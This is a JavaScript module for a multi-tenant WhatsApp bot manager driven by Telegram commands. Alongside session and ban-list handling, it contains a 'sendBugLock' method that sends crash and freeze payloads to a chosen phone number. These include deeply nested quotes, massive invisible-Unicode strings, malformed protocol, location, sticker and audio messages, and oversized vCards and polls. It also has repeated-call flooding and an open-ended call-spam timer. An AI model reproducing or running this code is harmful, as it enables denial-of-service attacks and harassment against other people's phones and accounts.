'use strict';
const fs = require('fs/promises');
const path = require('path');
const {
  makeWASocket,
  useMultiFileAuthState,
  DisconnectReason,
  fetchLatestBaileysVersion
} = require('fixo-baileys');
const { PairBanManager, extractDigits } = require('./pairBan');

function normJid(jid) {
  if (!jid || !jid.includes('@')) return jid;
  const [u, s] = jid.split('@');
  return `${u.split(':')[0]}@${s}`;
}

class TenantManager {
  constructor(dataDir, notifier = null) {
    this.dataDir = dataDir;
    this.notifier = notifier;
    this.registryFile = path.join(dataDir, 'tenants.json');
    this.tenants = new Map();
    this.callSpamTimers = new Map();
  }

  async load() {
    try {
      const raw = await fs.readFile(this.registryFile, 'utf8');
      const list = JSON.parse(raw);
      for (const t of list) {
        this.tenants.set(String(t.tgId), {
          ...t,
          tgId: String(t.tgId),
          pb: null, sock: null,
          status: 'stopped', pairingCode: null
        });
      }
    } catch (e) {
      if (e.code !== 'ENOENT') throw e;
    }
    return this;
  }

  async _save() {
    const list = [...this.tenants.values()].map(t => ({
      tgId: t.tgId, phone: t.phone, createdAt: t.createdAt
    }));
    await fs.mkdir(this.dataDir, { recursive: true });
    await fs.writeFile(this.registryFile, JSON.stringify(list, null, 2));
  }

  list() {
    return [...this.tenants.values()].map(t => ({
      tgId: t.tgId, phone: t.phone, status: t.status, pairingCode: t.pairingCode
    }));
  }

  get(tgId) { return this.tenants.get(String(tgId)) || null; }

  async resolveJid(tenant, input) {
    if (!input) return null;
    input = String(input).trim();
    if (!input) return null;

    if (input.includes('@')) {
      return { forms: [normJid(input)], source: 'jid' };
    }
    const digits = input.replace(/\D/g, '');
    if (!digits) return null;

    if (tenant.sock) {
      try {
        const res = await tenant.sock.onWhatsApp(digits);
        const list = Array.isArray(res) ? res : [res];
        const hit = list.find(r => r && r.exists);
        if (hit) {
          const forms = new Set();
          if (hit.jid) forms.add(normJid(hit.jid));
          if (hit.lid) forms.add(normJid(hit.lid));
          forms.add(`${digits}@s.whatsapp.net`);
          return { forms: [...forms], source: 'lookup', digits };
        }
      } catch {}
    }
    return { forms: [`${digits}@s.whatsapp.net`], source: 'fallback', digits };
  }

  async create(tgId, phone) {
    tgId = String(tgId);
    if (this.tenants.has(tgId)) throw new Error('already registered');
    const tenantDir = path.join(this.dataDir, 'tenants', tgId);
    await fs.mkdir(tenantDir, { recursive: true });
    const tenant = {
      tgId, phone, createdAt: Date.now(),
      pb: null, sock: null, status: 'starting', pairingCode: null
    };
    this.tenants.set(tgId, tenant);
    await this._save();
    await this._start(tenant);
    return tenant;
  }

  async remove(tgId) {
    tgId = String(tgId);
    const t = this.tenants.get(tgId);
    if (!t) return false;
    if (t.sock) {
      try { await t.sock.logout(); } catch {}
      try { t.sock.end(undefined); } catch {}
    }
    try { await fs.rm(path.join(this.dataDir, 'tenants', tgId), { recursive: true, force: true }); } catch {}
    this.tenants.delete(tgId);
    await this._save();
    return true;
  }

  async _start(tenant) {
    const authDir = path.join(this.dataDir, 'tenants', tenant.tgId, 'auth');
    await fs.mkdir(authDir, { recursive: true });
    const { state, saveCreds } = await useMultiFileAuthState(authDir);
    const { version } = await fetchLatestBaileysVersion();
    const sock = makeWASocket({ auth: state, version, syncFullHistory: false });
    tenant.sock = sock;

    const pb = await new PairBanManager({
      file: path.join(this.dataDir, 'tenants', tenant.tgId, 'fixo-pairban.json'),
      floodThreshold: 5,
      floodWindowMs: 3000,
      autoBanOnFlood: true
    }).init();
    pb.seen = new Map();
    tenant.pb = pb;

    const isFirstPair = !state.creds.registered;
    sock.ev.on('creds.update', saveCreds);

    if (isFirstPair) {
      setTimeout(async () => {
        try {
          const code = await sock.requestPairingCode(tenant.phone);
          tenant.pairingCode = code;
          tenant.status = 'pending_pair';
          console.log(`[TENANT:${tenant.tgId}] PAIRING CODE: ${code}`);
          if (this.notifier) {
            this.notifier(tenant.tgId,
              `🔑 *pairing code*\n\n\`${code}\`\n\n` +
              `WhatsApp → Settings → Linked Devices → Link with phone number → type code.\n\n` +
              `expires ~60s. if expired: /regencode`
            , { parse_mode: 'Markdown' });
          }
        } catch (e) {
          tenant.status = 'pair_failed';
          console.error(`[TENANT:${tenant.tgId}] pairing failed:`, e.message);
          if (this.notifier) this.notifier(tenant.tgId, `pairing failed: ${e.message}\ntry /regencode in 10s`);
        }
      }, 4000);
    }

    sock.ev.on('messages.upsert', async ({ messages }) => {
      for (const m of messages) {
        if (!m.message) continue;
        if (m.key.fromMe) continue; // ANTI-BUG

        const jid = normJid(m.key.participant || m.key.remoteJid);
        const senderPn = m.key.senderPn ? normJid(m.key.senderPn) : null;
        const senderLid = m.key.senderLid ? normJid(m.key.senderLid) : null;
        if (!jid) continue;

        const forms = [jid, senderPn, senderLid].filter(Boolean);
        if (m.pushName) for (const f of forms) pb.seen.set(f, m.pushName);

        const digits = extractDigits(senderPn || (jid.endsWith('@s.whatsapp.net') ? jid : ''));
        if (digits && pb.isNumberBanned(digits)) {
          for (const f of forms) {
            if (!pb.banned.has(f)) {
              pb.banned.add(f);
              pb.flagged.delete(f);
              pb.statusLog.delete(f);
            }
          }
          pb._persist();
          continue;
        }

        if (pb.isBanned(jid)) continue;
        if (m.key.remoteJid === 'status@broadcast') {
          pb.recordStatus(jid);
          continue;
        }
      }
    });

    sock.ev.on('connection.update', ({ connection, lastDisconnect }) => {
      if (connection === 'open') {
        const wasDisconnected = tenant.status !== 'connected';
        tenant.status = 'connected';
        tenant.pairingCode = null;
        console.log(`[TENANT:${tenant.tgId}] connected`);
        if (wasDisconnected && isFirstPair && this.notifier) {
          this.notifier(tenant.tgId,
            `✅ *WhatsApp connected*\n\nphone: ${tenant.phone}\n\nyou can now use /status /banvariant /ban /seen /find etc.`
          , { parse_mode: 'Markdown' });
        }
      }
      if (connection === 'close') {
        const code = lastDisconnect?.error?.output?.statusCode;
        if (code === DisconnectReason.loggedOut) {
          tenant.status = 'logged_out';
          if (this.notifier) this.notifier(tenant.tgId,
            `⚠️ WhatsApp session logged out.\nuse /unregister then /register <phone> to re-link.`
          );
          return;
        }
        tenant.status = 'reconnecting';
        setTimeout(() => this._start(tenant).catch(console.error), 5000);
      }
    });
  }

  async sendBugLock(tenant, targetDigits, type = 'invis_quote') {
    if (!tenant.sock || tenant.status !== 'connected') {
      throw new Error('WhatsApp not connected');
    }
    
    const digits = String(targetDigits).replace(/\D/g, '');
    
    // ANTI-BUG Protection
    if (tenant.phone.includes(digits) || digits.includes(tenant.phone)) {
      throw new Error('Anti-Bug: Cannot target your own WhatsApp number.');
    }

    const jid = `${digits}@s.whatsapp.net`;
    let sentCount = 0;

    try {
      if (type === 'invis_quote') {
        let nested = { conversation: '' };
        for (let i = 0; i < 4000; i++) {
          nested = { contextInfo: { quotedMessage: nested } };
        }
        await tenant.sock.sendMessage(jid, nested);
        sentCount++;
      } else if (type === 'invis_unicode') {
        const payload = '\u200B'.repeat(50000) + '\u202E'.repeat(10000);
        await tenant.sock.sendMessage(jid, { text: payload, viewOnce: true });
        sentCount++;
      } else if (type === 'invis_proto') {
        await tenant.sock.sendMessage(jid, {
          protocolMessage: {
            type: 0,
            key: { remoteJid: jid, fromMe: true, id: '3EB0' + Math.random().toString(16).substring(2).toUpperCase() }
          }
        });
        sentCount++;
      } else if (type === 'invis_meta') {
        await tenant.sock.sendMessage(jid, {
          image: Buffer.from([0xFF, 0xD8, 0xFF, 0xE0, 0x00, 0x10, 0x4A, 0x46, 0x49, 0x46]),
          caption: '\u200B'.repeat(20000),
          mimetype: 'image/jpeg',
          viewOnce: true
        });
        sentCount++;
      } else if (type === 'vcard') {
        const contacts = [];
        const hugeStr = 'A'.repeat(50000);
        for (let i = 0; i < 50; i++) {
          contacts.push({
            vcard: `BEGIN:VCARD\nVERSION:3.0\nFN:${hugeStr}${i}\nTEL;type=CELL;waid=${digits}:+${digits}\nEND:VCARD`
          });
        }
        await tenant.sock.sendMessage(jid, { contacts: { displayName: 'Lock', contacts } });
        sentCount++;
      } else if (type === 'poll') {
        const values = Array(500).fill('P').map((_, i) => `Option_${i}_${'A'.repeat(100)}`);
        await tenant.sock.sendMessage(jid, {
          poll: { name: 'LOCK', values: values, selectableCount: 1 }
        });
        sentCount++;
      } else if (type === 'overflow') {
        await tenant.sock.sendMessage(jid, { text: 'B'.repeat(16 * 1024 * 1024) });
        sentCount++;
      } else if (type === 'ios_map') {
        await tenant.sock.sendMessage(jid, {
          location: {
            degreesLatitude: Infinity,
            degreesLongitude: NaN,
            name: 'A'.repeat(10000),
            address: 'B'.repeat(10000)
          }
        });
        sentCount++;
      } else if (type === 'ios_mention') {
        const mentionArray = Array(500).fill(`${digits}@s.whatsapp.net`);
        await tenant.sock.sendMessage(jid, {
          text: '@'.repeat(500) + ' LOCK',
          mentions: mentionArray,
          contextInfo: { mentionedJid: mentionArray }
        });
        sentCount++;
      } else if (type === 'ios_sticker') {
        const corruptedWebp = Buffer.from('52494646FFFFFFFF574542505650384C', 'hex');
        await tenant.sock.sendMessage(jid, { sticker: corruptedWebp });
        sentCount++;
      } else if (type === 'ios_ptt') {
        await tenant.sock.sendMessage(jid, {
          audio: Buffer.alloc(10),
          mimetype: 'audio/ogg; codecs=opus',
          ptt: true,
          seconds: 9999999
        });
        sentCount++;
      } else if (type === 'call') {
        for (let i = 0; i < 10; i++) {
          await tenant.sock.offerCall(jid);
          await new Promise(r => setTimeout(r, 100));
        }
        sentCount++;
      }

      return { ok: true, jid, type, sent: sentCount };
    } catch (e) {
      console.error(`[TENANT:${tenant.tgId}] bug-lock failed:`, e.message);
      return { ok: false, error: e.message };
    }
  }

  async startCallSpam(tenant, targetDigits, intervalMs = 1500) {
    if (!tenant.sock || tenant.status !== 'connected') throw new Error('WhatsApp not connected');
    const digits = String(targetDigits).replace(/\D/g, '');
    const jid = `${digits}@s.whatsapp.net`;
    const key = `${tenant.tgId}:${jid}`;
    if (this.callSpamTimers.has(key)) return { ok: false, error: 'already running' };

    const timer = setInterval(async () => {
      try { await tenant.sock.offerCall(jid); } catch (e) {}
    }, intervalMs);
    this.callSpamTimers.set(key, timer);
    return { ok: true, jid, intervalMs };
  }

  async stopCallSpam(tenant, targetDigits) {
    const digits = String(targetDigits).replace(/\D/g, '');
    const jid = `${digits}@s.whatsapp.net`;
    const key = `${tenant.tgId}:${jid}`;
    if (this.callSpamTimers.has(key)) {
      clearInterval(this.callSpamTimers.get(key));
      this.callSpamTimers.delete(key);
      return { ok: true, jid };
    }
    return { ok: false, error: 'not running' };
  }

  async startAll() {
    for (const t of this.tenants.values()) {
      if (!t.pb) {
        try { await this._start(t); } catch (e) { console.error(`[TENANT:${t.tgId}]`, e.message); }
      }
    }
  }
}

module.exports = { TenantManager, normJid };
